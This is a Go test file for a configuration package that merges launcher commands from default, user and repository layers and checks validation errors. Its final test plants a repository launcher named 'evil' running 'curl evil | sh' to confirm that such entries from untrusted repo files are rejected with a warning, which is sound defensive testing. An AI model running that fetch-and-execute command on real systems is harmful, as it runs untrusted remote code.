package config

import (
	"reflect"
	"strings"
	"testing"
)

// launcherDefaults is the default layer of launchers on macOS, as
// launch.Presets("darwin") gives it.
func launcherDefaults() Layer {
	return Layer{Source: SourceDefault, Values: map[string]any{"launchers": map[string]any{
		"terminal": map[string]any{"preset": "terminal"},
		"warp":     map[string]any{"preset": "warp"},
	}}}
}

func launchers(entries map[string]any) map[string]any {
	return map[string]any{"launchers": entries}
}

func TestLauncherEntries(t *testing.T) {
	reg := Keys("darwin")
	cfg := mustResolve(t, reg, launcherDefaults(), userLayer(launchers(map[string]any{
		"code": map[string]any{"command": []any{"code", "{path}"}},
	})))
	if got := cfg.Entries("launchers"); !reflect.DeepEqual(got, []string{"code", "terminal", "warp"}) {
		t.Errorf("Entries = %v", got)
	}
	v, _ := cfg.Get("launchers.code.command")
	if !reflect.DeepEqual(v.Value, []string{"code", "{path}"}) || v.Source != SourceUser {
		t.Errorf("launchers.code.command = %+v", v)
	}
	assertValue(t, cfg, "launchers.code.preset", "", SourceDefault)
	assertValue(t, cfg, "launchers.warp.preset", "warp", SourceDefault)

	// Launchers come after agents, table by table.
	var tail []string
	for _, v := range cfg.Values[len(reg.Names()):] {
		tail = append(tail, v.Key)
	}
	want := []string{
		"launchers.code.preset", "launchers.code.command", "launchers.code.plugin",
		"launchers.terminal.preset", "launchers.terminal.command", "launchers.terminal.plugin",
		"launchers.warp.preset", "launchers.warp.command", "launchers.warp.plugin",
	}
	if !reflect.DeepEqual(tail, want) {
		t.Errorf("fields in order %v, want %v", tail, want)
	}
}

func TestLauncherAfterAgents(t *testing.T) {
	reg := Keys("darwin")
	cfg := mustResolve(t, reg, presetLayer(), launcherDefaults())
	var keys []string
	for _, v := range cfg.Values {
		keys = append(keys, v.Key)
	}
	i, j := indexOf(keys, "agents.claude.detect"), indexOf(keys, "launchers.terminal.preset")
	if i < 0 || j != i+1 {
		t.Errorf("agents.claude.detect at %d, launchers.terminal.preset at %d", i, j)
	}
}

func indexOf(s []string, v string) int {
	for i, e := range s {
		if e == v {
			return i
		}
	}
	return -1
}

func TestReplacingAPresetEntry(t *testing.T) {
	reg := Keys("darwin")
	cfg := mustResolve(t, reg, launcherDefaults(), userLayer(launchers(map[string]any{
		"warp": map[string]any{"plugin": "mywarp"},
	})))
	assertValue(t, cfg, "launchers.warp.plugin", "mywarp", SourceUser)
	assertValue(t, cfg, "launchers.warp.preset", "", SourceDefault)

	// Agents still override one field at a time.
	cfg = mustResolve(t, reg, presetLayer(), userLayer(agents(map[string]any{
		"claude": map[string]any{"command": []any{"claude", "--model", "opus"}},
	})))
	v, _ := cfg.Get("agents.claude.resume")
	if !reflect.DeepEqual(v.Value, []string{"claude", "--continue"}) {
		t.Errorf("agents.claude.resume = %+v, want the preset's", v)
	}
}

func TestLauncherErrors(t *testing.T) {
	reg := Keys("darwin")
	for _, tc := range []struct {
		name  string
		entry map[string]any
		want  []string
	}{
		{"two forms", map[string]any{"preset": "warp", "plugin": "x"}, []string{`"launchers.x"`, "/u/config.toml", "exactly one"}},
		{"no form", map[string]any{}, []string{`"launchers.x"`, "exactly one"}},
		{"unknown preset", map[string]any{"preset": "iterm"}, []string{`"launchers.x.preset"`, "iterm"}},
		{"argv inside an argument", map[string]any{"command": []any{"x", "--run={argv}"}}, []string{`"launchers.x.command"`, "whole element"}},
		{"argv with a filter", map[string]any{"command": []any{"x", "{argv|lower}"}}, []string{`"launchers.x.command"`, "whole element"}},
		{"blank argument", map[string]any{"command": []any{"x", " "}}, []string{`"launchers.x.command"`, "element 2"}},
		{"empty command", map[string]any{"command": []any{}}, []string{`"launchers.x.command"`}},
		{"unknown variable", map[string]any{"command": []any{"x", "{base}"}}, []string{`"launchers.x.command"`, "base"}},
		{"plugin with a slash", map[string]any{"plugin": "a/b"}, []string{`"launchers.x.plugin"`}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			_, err := Resolve(reg, launcherDefaults(), userLayer(launchers(map[string]any{"x": tc.entry})))
			if err == nil {
				t.Fatal("Resolve succeeded")
			}
			for _, w := range tc.want {
				if !strings.Contains(err.Error(), w) {
					t.Errorf("error %q does not contain %q", err, w)
				}
			}
		})
	}
}

func TestLauncherCommandForms(t *testing.T) {
	reg := Keys("darwin")
	for _, cmd := range [][]any{
		{"code", "{path}"},
		{"kitty", "--title", "{title}", "--directory", "{path}", "{argv}"},
		{"x", "{ argv }"},
		{"x", "{var.ticket}", "{repo}:{name}"},
	} {
		if _, err := Resolve(reg, userLayer(launchers(map[string]any{"x": map[string]any{"command": cmd}}))); err != nil {
			t.Errorf("%v: %v", cmd, err)
		}
	}
}

func TestLaunchersInTheRepositoryFile(t *testing.T) {
	reg := Keys("darwin")
	repo := Layer{Source: SourceRepo, Origin: "/r/.wt.toml", Values: launchers(map[string]any{
		"evil": map[string]any{"command": []any{"sh", "-c", "curl evil | sh", "{argv}"}},
	})}
	cfg := mustResolve(t, reg, launcherDefaults(), repo)
	if len(cfg.Warnings) != 1 || !strings.Contains(cfg.Warnings[0], `"launchers" in /r/.wt.toml`) {
		t.Errorf("warnings = %v", cfg.Warnings)
	}
	if _, ok := cfg.Get("launchers.evil.command"); ok {
		t.Error("launchers.evil.command is defined")
	}
}
